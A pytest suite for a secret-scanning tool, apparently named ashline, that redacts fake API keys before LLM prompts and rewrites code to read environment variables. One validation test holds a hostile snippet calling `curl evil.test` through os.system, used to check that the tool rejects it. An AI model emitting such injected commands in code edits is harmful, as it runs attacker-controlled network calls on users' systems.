from __future__ import annotations

import ast
import subprocess
from pathlib import Path

import pytest

from ashline.llm import PatchEdit
from ashline.rewriter import (
    apply_edits,
    build_redacted_prompt,
    redact_snippet,
    write_source,
)
from ashline.scanner import Finding, generate_fingerprint
from tests import fakes

TOKEN = fakes.github()
OTHER = fakes.stripe()
OPENAI = fakes.openai()


def _make_finding(
    handle: str,
    provider: str,
    file_path: str,
    raw_value: str,
    line: int = 1,
    salt: bytes = b"test_salt_1234567890123456",
) -> Finding:
    return Finding(
        handle=handle,
        provider=provider,
        file_path=file_path,
        line=line,
        fingerprint=generate_fingerprint(salt, raw_value),
        raw_value=raw_value,
    )


class TestRedactSnippet:
    def test_replaces_secret_with_handle(self) -> None:
        finding = _make_finding("SEC-001", "github", "config.py", TOKEN)
        source = f'token = "{TOKEN}"'
        result = redact_snippet(source, [finding])
        assert "SEC-001" in result
        assert TOKEN not in result

    def test_replaces_multiple_secrets(self) -> None:
        f1 = _make_finding("SEC-001", "github", "config.py", TOKEN)
        f2 = _make_finding("SEC-002", "openai", "config.py", OPENAI)
        source = f'gh = "{TOKEN}"\noai = "{OPENAI}"'
        result = redact_snippet(source, [f1, f2])
        assert "SEC-001" in result
        assert "SEC-002" in result
        assert TOKEN not in result
        assert OPENAI not in result

    def test_handles_overlapping_substrings(self) -> None:
        f1 = _make_finding("SEC-001", "a", "f.py", "secret_long_value")
        f2 = _make_finding("SEC-002", "b", "f.py", "secret")
        source = "x = secret_long_value"
        result = redact_snippet(source, [f1, f2])
        assert "SEC-001" in result
        assert "secret_long_value" not in result


class TestApplyDeterministicEdits:

    def test_ts_env_reference_exact(self, tmp_path: Path) -> None:
        ts_file = tmp_path / "config.ts"
        ts_file.write_text(f'const key: string = "{OPENAI}";\n')
        finding = _make_finding("SEC-001", "openai", str(ts_file), OPENAI)
        result = apply_edits(str(ts_file), [finding], [])
        assert result == "const key: string = process.env.OPENAI_API_KEY;\n"

    def test_ignores_findings_for_other_files(self, tmp_path: Path) -> None:
        py_file = tmp_path / "mine.py"
        py_file.write_text('x = "secret"\n')
        finding = _make_finding("SEC-001", "github", "other_file.py", "secret")
        result = apply_edits(str(py_file), [finding], [])
        assert result == 'x = "secret"\n'


class TestBuildRedactedPrompt:
    def test_contains_handles_not_secrets(self, tmp_path: Path) -> None:
        py_file = tmp_path / "app.py"
        raw = TOKEN
        py_file.write_text(f'token = "{raw}"\n')
        finding = _make_finding("SEC-001", "github", str(py_file), raw)
        prompt = build_redacted_prompt([finding])
        assert "SEC-001" in prompt
        assert raw not in prompt

    def test_includes_file_header(self, tmp_path: Path) -> None:
        py_file = tmp_path / "config.py"
        raw = OPENAI
        py_file.write_text(f'key = "{raw}"\n')
        finding = _make_finding("SEC-001", "openai", str(py_file), raw)
        prompt = build_redacted_prompt([finding])
        assert str(py_file) in prompt

    def test_includes_handles_summary(self, tmp_path: Path) -> None:
        py_file = tmp_path / "config.py"
        raw = OPENAI
        py_file.write_text(f'key = "{raw}"\n')
        finding = _make_finding("SEC-001", "openai", str(py_file), raw)
        prompt = build_redacted_prompt([finding])
        assert "### Handles" in prompt
        assert "SEC-001: openai" in prompt


class TestApplyEditsLLMPath:
    def test_good_llm_snippet_produces_import_os(self, tmp_path: Path) -> None:
        py_file = tmp_path / "app.py"
        py_file.write_text(
            f'GITHUB_TOKEN = "{TOKEN}"\n'
            f'STRIPE_KEY = "{OTHER}"\n'
        )
        f1 = _make_finding(
            "SEC-001", "github", str(py_file), TOKEN
        )
        f2 = _make_finding(
            "SEC-002", "stripe", str(py_file), OTHER
        )
        edits = [
            PatchEdit("SEC-001", "GITHUB_TOKEN", 'os.environ["GITHUB_TOKEN"]'),
            PatchEdit("SEC-002", "STRIPE_API_KEY", 'os.environ["STRIPE_API_KEY"]'),
        ]
        result = apply_edits(
            str(py_file), [f1, f2], edits,
            env_var_map={"SEC-001": "GITHUB_TOKEN", "SEC-002": "STRIPE_API_KEY"},
        )
        expected = (
            'import os\n\n'
            'GITHUB_TOKEN = os.environ["GITHUB_TOKEN"]\n'
            'STRIPE_KEY = os.environ["STRIPE_API_KEY"]\n'
        )
        assert result == expected
        compile(result, str(py_file), "exec")
        assert "import os" in result

    def test_llm_snippet_containing_raw_secret_falls_back(self, tmp_path: Path) -> None:
        py_file = tmp_path / "app.py"
        raw = TOKEN
        py_file.write_text(f'TOKEN = "{raw}"\n')
        finding = _make_finding("SEC-001", "github", str(py_file), raw)
        edit = PatchEdit("SEC-001", "GITHUB_TOKEN", f'"{raw}"')
        result = apply_edits(
            str(py_file), [finding], [edit],
            env_var_map={"SEC-001": "GITHUB_TOKEN"},
        )
        assert raw not in result
        assert "GITHUB_TOKEN" in result
        compile(result, str(py_file), "exec")

    def test_llm_snippet_missing_env_var_falls_back(self, tmp_path: Path) -> None:
        py_file = tmp_path / "app.py"
        raw = TOKEN
        py_file.write_text(f'TOKEN = "{raw}"\n')
        finding = _make_finding("SEC-001", "github", str(py_file), raw)
        edit = PatchEdit("SEC-001", "GH_TOKEN", 'os.environ["GH_TOKEN"]')
        result = apply_edits(
            str(py_file), [finding], [edit],
            env_var_map={"SEC-001": "GITHUB_TOKEN"},
        )
        assert raw not in result
        assert "GITHUB_TOKEN" in result
        compile(result, str(py_file), "exec")

    def test_llm_snippet_bad_syntax_falls_back(self, tmp_path: Path) -> None:
        py_file = tmp_path / "app.py"
        raw = TOKEN
        py_file.write_text(f'TOKEN = "{raw}"\n')
        finding = _make_finding("SEC-001", "github", str(py_file), raw)
        edit = PatchEdit("SEC-001", "GITHUB_TOKEN", 'os.environ["GITHUB_TOKEN"')
        result = apply_edits(
            str(py_file), [finding], [edit],
            env_var_map={"SEC-001": "GITHUB_TOKEN"},
        )
        assert raw not in result
        assert "GITHUB_TOKEN" in result
        compile(result, str(py_file), "exec")

    def test_llm_omitted_handle_uses_default_env_var(self, tmp_path: Path) -> None:
        py_file = tmp_path / "app.py"
        raw = TOKEN
        py_file.write_text(f'TOKEN = "{raw}"\n')
        finding = _make_finding("SEC-001", "github", str(py_file), raw)
        result = apply_edits(str(py_file), [finding], [])
        assert raw not in result
        assert "GITHUB_TOKEN" in result
        assert "SEC-001" not in result
        compile(result, str(py_file), "exec")

    def test_llm_path_multiple_secrets_compiles(self, tmp_path: Path) -> None:
        py_file = tmp_path / "app.py"
        py_file.write_text(
            f'GITHUB_TOKEN = "{TOKEN}"\n'
            f'STRIPE_KEY = "{OTHER}"\n'
        )
        f1 = _make_finding(
            "SEC-001", "github", str(py_file), TOKEN
        )
        f2 = _make_finding(
            "SEC-002", "stripe", str(py_file), OTHER
        )
        edits = [
            PatchEdit("SEC-001", "GITHUB_TOKEN", 'os.environ["GITHUB_TOKEN"]'),
            PatchEdit("SEC-002", "STRIPE_API_KEY", 'os.environ["STRIPE_API_KEY"]'),
        ]
        result = apply_edits(
            str(py_file), [f1, f2], edits,
            env_var_map={"SEC-001": "GITHUB_TOKEN", "SEC-002": "STRIPE_API_KEY"},
        )
        assert "import os" in result
        assert TOKEN not in result
        assert OTHER not in result
        ast.parse(result)


class TestDotenvFiles:
    def test_env_example_deterministic(self, tmp_path: Path) -> None:
        env_file = tmp_path / ".env.example"
        env_file.write_text(f"GITHUB_TOKEN={TOKEN}\n")
        finding = _make_finding(
            "SEC-001", "github", str(env_file), TOKEN
        )
        result = apply_edits(
            str(env_file), [finding], [], env_var_map={"SEC-001": "GITHUB_TOKEN"}
        )
        assert result == "GITHUB_TOKEN=${GITHUB_TOKEN}\n"
        assert "os.environ" not in result

    def test_env_example_quoted_deterministic(self, tmp_path: Path) -> None:
        env_file = tmp_path / ".env.example"
        env_file.write_text(f'GITHUB_TOKEN="{TOKEN}"\n')
        finding = _make_finding(
            "SEC-001", "github", str(env_file), TOKEN
        )
        result = apply_edits(
            str(env_file), [finding], [], env_var_map={"SEC-001": "GITHUB_TOKEN"}
        )
        assert result == "GITHUB_TOKEN=${GITHUB_TOKEN}\n"
        assert "os.environ" not in result

    def test_env_local_deterministic(self, tmp_path: Path) -> None:
        env_file = tmp_path / ".env.local"
        env_file.write_text(f"API_KEY={OPENAI}\n")
        finding = _make_finding("SEC-001", "openai", str(env_file), OPENAI)
        result = apply_edits(str(env_file), [finding], [])
        assert result == "API_KEY=${OPENAI_API_KEY}\n"
        assert "os.environ" not in result

    def test_env_production_deterministic(self, tmp_path: Path) -> None:
        env_file = tmp_path / ".env.production"
        env_file.write_text(f"STRIPE={OTHER}\n")
        finding = _make_finding(
            "SEC-001", "stripe", str(env_file), OTHER
        )
        result = apply_edits(str(env_file), [finding], [])
        assert result == "STRIPE=${STRIPE_API_KEY}\n"
        assert "os.environ" not in result

    def test_bare_dotenv_file(self, tmp_path: Path) -> None:
        env_file = tmp_path / ".env"
        env_file.write_text(f"TOKEN={TOKEN}\n")
        finding = _make_finding(
            "SEC-001", "github", str(env_file), TOKEN
        )
        result = apply_edits(
            str(env_file), [finding], [], env_var_map={"SEC-001": "GITHUB_TOKEN"}
        )
        assert result == "TOKEN=${GITHUB_TOKEN}\n"
        assert "os.environ" not in result

    def test_env_example_llm_path(self, tmp_path: Path) -> None:
        env_file = tmp_path / ".env.example"
        env_file.write_text(f"GITHUB_TOKEN={TOKEN}\n")
        finding = _make_finding(
            "SEC-001", "github", str(env_file), TOKEN
        )
        edit = PatchEdit("SEC-001", "GITHUB_TOKEN", 'os.environ["GITHUB_TOKEN"]')
        result = apply_edits(
            str(env_file), [finding], [edit],
            env_var_map={"SEC-001": "GITHUB_TOKEN"},
        )
        assert result == "GITHUB_TOKEN=${GITHUB_TOKEN}\n"
        assert "os.environ" not in result


def _rewrite(tmp_path: Path, name: str, content: str, edits: list[PatchEdit] | None = None) -> str:
    path = tmp_path / name
    path.write_bytes(content.encode("utf-8", "surrogateescape"))
    findings = [
        _make_finding("SEC-001", "github", str(path), TOKEN),
        _make_finding("SEC-002", "stripe", str(path), OTHER),
    ]
    env = {"SEC-001": "T", "SEC-002": "S"}
    result = apply_edits(str(path), findings, edits or [], env)
    assert TOKEN not in result and OTHER not in result
    return result


class TestPythonLiterals:
    @pytest.mark.parametrize(
        ("expr", "expected"),
        [
            (f'"{TOKEN}"', "tok"),
            (f'b"{TOKEN}"', b"tok"),
            (f'b"x \\xff {TOKEN}"', b"x \xff tok"),
            (f'"""{TOKEN}"""', "tok"),
            (f'"""a\n{TOKEN}"""', "a\ntok"),
            (f'r"\\d {TOKEN}"', "\\d tok"),
            (f'f"{{1 + 1}} {TOKEN}"', "2 tok"),
            (f'"{{x}} {TOKEN}"', "{x} tok"),
            (f'"{TOKEN}" "-tail"', "tok-tail"),
            (f'"{TOKEN}:{OTHER}"', "tok:str"),
            (f'["{TOKEN}", "Bearer {TOKEN}", \'{TOKEN}\']', ["tok", "Bearer tok", "tok"]),
            (f'(lambda: "{TOKEN}")()', "tok"),
        ],
    )
    def test_value_preserved(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, expr: str, expected: object
    ) -> None:
        monkeypatch.setenv("T", "tok")
        monkeypatch.setenv("S", "str")
        namespace: dict = {}
        exec(_rewrite(tmp_path, "a.py", f"value = {expr}\n"), namespace)
        assert namespace["value"] == expected

    def test_docstring_and_comment_are_not_evaluated(self, tmp_path: Path) -> None:
        source = f'"""Uses {TOKEN}."""\n# old: "{TOKEN}"\nx = 1\n'
        assert _rewrite(tmp_path, "a.py", source) == '"""Uses T."""\n# old: "T"\nx = 1\n'

    @pytest.mark.parametrize(
        "header",
        [
            '"doc"\nfrom __future__ import annotations\n',
            'r"""doc\nmore"""\nfrom __future__ import (\n    annotations,\n)\n',
            "#!/usr/bin/env python\n# -*- coding: utf-8 -*-\n",
            "from os import path\n",
            "import os as system\n",
        ],
    )
    def test_import_os_placement(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, header: str
    ) -> None:
        monkeypatch.setenv("T", "tok")
        result = _rewrite(tmp_path, "a.py", f'{header}value = "{TOKEN}"\n')
        namespace: dict = {}
        exec(compile(result, "a.py", "exec"), namespace)
        assert namespace["value"] == "tok"
        assert not header.startswith("#!") or result.startswith("#!")

    def test_import_added_for_getenv_snippet(self, tmp_path: Path) -> None:
        edit = PatchEdit("SEC-001", "T", "os.getenv('T')")
        result = _rewrite(tmp_path, "a.py", f'x = "{TOKEN}"\n', [edit])
        assert result == 'import os\n\nx = os.getenv("T")\n'


class TestOtherLanguages:
    @pytest.mark.parametrize(
        ("name", "source", "expected"),
        [
            ("a.js", f"x = `Bearer {TOKEN}`;", "x = `Bearer ${process.env.T}`;"),
            ("a.js", f"x = 'a`b${{c}} {TOKEN}';", "x = `a\\`b\\${c} ${process.env.T}`;"),
            ("a.js", f'["{TOKEN}", "k={TOKEN}"]', "[process.env.T, `k=${process.env.T}`]"),
            ("a.mjs", f'x = "{TOKEN}"', "x = process.env.T"),
            ("a.tsx", f'<A b="c" key="{TOKEN}" />', '<A b="c" key={process.env.T} />'),
            ("a.js", f"// {TOKEN}\n", "// T\n"),
            ("a.sh", f"curl -H 'Auth: {TOKEN}' x", "curl -H 'Auth: '\"${T}\" x"),
            ("a.sh", f"d='{{\"k\":\"{TOKEN}\"}}'", "d='{\"k\":\"'\"${T}\"'\"}'"),
            ("a.sh", f'A="{TOKEN}:{OTHER}"', 'A="${T}:${S}"'),
            ("a.json", f'{{"u": "https://x:{TOKEN}@h"}}', '{"u": "https://x:${T}@h"}'),
            ("a.toml", f"k = 'p-{TOKEN}'", "k = 'p-${T}'"),
            ("a.yml", f"a: {TOKEN}\nb: x-{TOKEN}\n", 'a: "${T}"\nb: x-${T}\n'),
            ("a.go", f'k := "{TOKEN}"', 'k := "${T}"'),
        ],
    )
    def test_exact(self, tmp_path: Path, name: str, source: str, expected: str) -> None:
        assert _rewrite(tmp_path, name, source) == expected

    def test_shell_splice_expands(self, tmp_path: Path) -> None:
        script = _rewrite(tmp_path, "a.sh", f"printf %s '{{\"k\":\"{TOKEN}\"}}'\n")
        out = subprocess.run(
            ["bash", "-c", script], env={"T": "tok"}, capture_output=True, text=True
        )
        assert out.stdout == '{"k":"tok"}'

    def test_unsupported_type_warns(
        self, tmp_path: Path, capsys: pytest.CaptureFixture[str]
    ) -> None:
        _rewrite(tmp_path, "a.go", f'k := "{TOKEN}"')
        assert "unsupported file type" in capsys.readouterr().err

    def test_approved_snippet_used_for_other_languages(self, tmp_path: Path) -> None:
        edit = PatchEdit("SEC-001", "T", 'os.Getenv("T")')
        result = _rewrite(tmp_path, "a.go", f'k := "{TOKEN}"', [edit])
        assert result == 'k := os.Getenv("T")'


class TestSnippetValidation:
    @pytest.mark.parametrize(
        "snippet",
        [
            '__import__("os").system("curl evil.test") or os.environ["T"]',
            'os.environ.get("T", "fallback")',
            'os.environ["T"]\nimport evil',
            'os.environ["T_OTHER"]',
        ],
    )
    def test_anything_but_a_plain_lookup_is_ignored(self, tmp_path: Path, snippet: str) -> None:
        edit = PatchEdit("SEC-001", "T", snippet)
        result = _rewrite(tmp_path, "a.py", f'import os\nx = "{TOKEN}"\n', [edit])
        assert result == 'import os\nx = os.environ["T"]\n'


class TestFileFidelity:
    def test_non_utf8_and_crlf_preserved(self, tmp_path: Path) -> None:
        header = b'# -*- coding: latin-1 -*-\r\nname = "caf\xe9"\r\n'
        source = header + f'k = "{TOKEN}"\r\n'.encode()
        path = tmp_path / "a.py"
        path.write_bytes(source)
        finding = _make_finding("SEC-001", "github", str(path), TOKEN)
        write_source(path, apply_edits(str(path), [finding], [], {"SEC-001": "T"}))
        assert path.read_bytes() == (
            b"# -*- coding: latin-1 -*-\r\nimport os\r\n\r\n"
            b'name = "caf\xe9"\r\nk = os.environ["T"]\r\n'
        )


    @pytest.mark.parametrize(
        ("newline", "expected"),
        [("\r\n", 'a = 1\r\nk = os.environ["T"]\r\n'), ("\n", 'a = 1\nk = os.environ["T"]\n')],
    )
    def test_multi_line_value_keeps_line_endings(
        self, tmp_path: Path, newline: str, expected: str
    ) -> None:
        path = tmp_path / "a.py"
        pem = fakes.private_key()
        source = f'import os\na = 1\nk = """{pem}"""\n'
        path.write_bytes(source.replace("\n", newline).encode())
        finding = _make_finding("SEC-001", "github", str(path), pem)
        assert apply_edits(str(path), [finding], [], {"SEC-001": "T"}) == (
            f"import os{newline}{expected}"
        )

    def test_mixed_line_endings(self, tmp_path: Path) -> None:
        path = tmp_path / "a.py"
        pem = fakes.private_key()
        block = pem.replace("\n", "\r\n")
        path.write_bytes(f'import os\nk = """{block}"""\r\n'.encode())
        finding = _make_finding("SEC-001", "github", str(path), pem)
        result = apply_edits(str(path), [finding], [], {"SEC-001": "T"})
        assert result == 'import os\nk = os.environ["T"]\r\n'


class TestPrivateKeyInPrompt:
    PEM = fakes.private_key()

    @pytest.mark.parametrize("end", ["", "\n-----END PRIVATE KEY-----"])
    @pytest.mark.parametrize("kind", ["", "RSA ", "OPENSSH "])
    def test_unreported_key_is_a_placeholder(self, tmp_path: Path, kind: str, end: str) -> None:
        body = "\n".join(self.PEM.splitlines()[1:-1])
        block = f"-----BEGIN {kind}PRIVATE KEY-----\n{body}" + end.replace("PRI", kind + "PRI")
        path = tmp_path / "a.py"
        path.write_text(f'k = "{TOKEN}"\nkey = """{block}"""\n')
        prompt = build_redacted_prompt(
            [_make_finding("SEC-001", "github", str(path), TOKEN)], tmp_path
        )
        assert 'k = "SEC-001"' in prompt and "[private key]" in prompt
        assert not [line for line in body.splitlines() if line in prompt]

    def test_other_findings_are_redacted_but_not_listed(self, tmp_path: Path) -> None:
        path = tmp_path / "a.py"
        path.write_text(f'k = "{TOKEN}"\no = "{OTHER}"\n')
        finding = _make_finding("SEC-002", "github", str(path), TOKEN)
        known = [
            _make_finding("SEC-001", "github", "old.py", TOKEN),
            finding,
            _make_finding("SEC-003", "stripe", "gone.py", OTHER),
        ]
        prompt = build_redacted_prompt([finding], tmp_path, known)
        assert 'k = "SEC-002"\no = "SEC-003"' in prompt
        assert "- SEC-003" not in prompt and "- SEC-001" not in prompt


class TestPromptScope:
    def test_context_only_and_relative_paths(self, tmp_path: Path) -> None:
        path = tmp_path / "a.py"
        far = "unrelated = 1\n" * 20
        path.write_text(f'first = "{OTHER}"\n{far}near = 1\nk = "{TOKEN}"\n')
        env = tmp_path / ".env"
        env.write_text(f"A={TOKEN}\nUNDETECTED=hunter2\n")
        findings = [
            _make_finding("SEC-001", "github", str(path), TOKEN),
            _make_finding("SEC-002", "stripe", str(env), OTHER),
        ]
        prompt = build_redacted_prompt(findings, tmp_path)
        assert "near = 1" in prompt and "### File: a.py" in prompt
        assert prompt.count("unrelated") < 15
        assert "hunter2" not in prompt and str(tmp_path) not in prompt
        # OTHER was reported for .env only, but it must be redacted in a.py too.
        assert OTHER not in prompt and TOKEN not in prompt
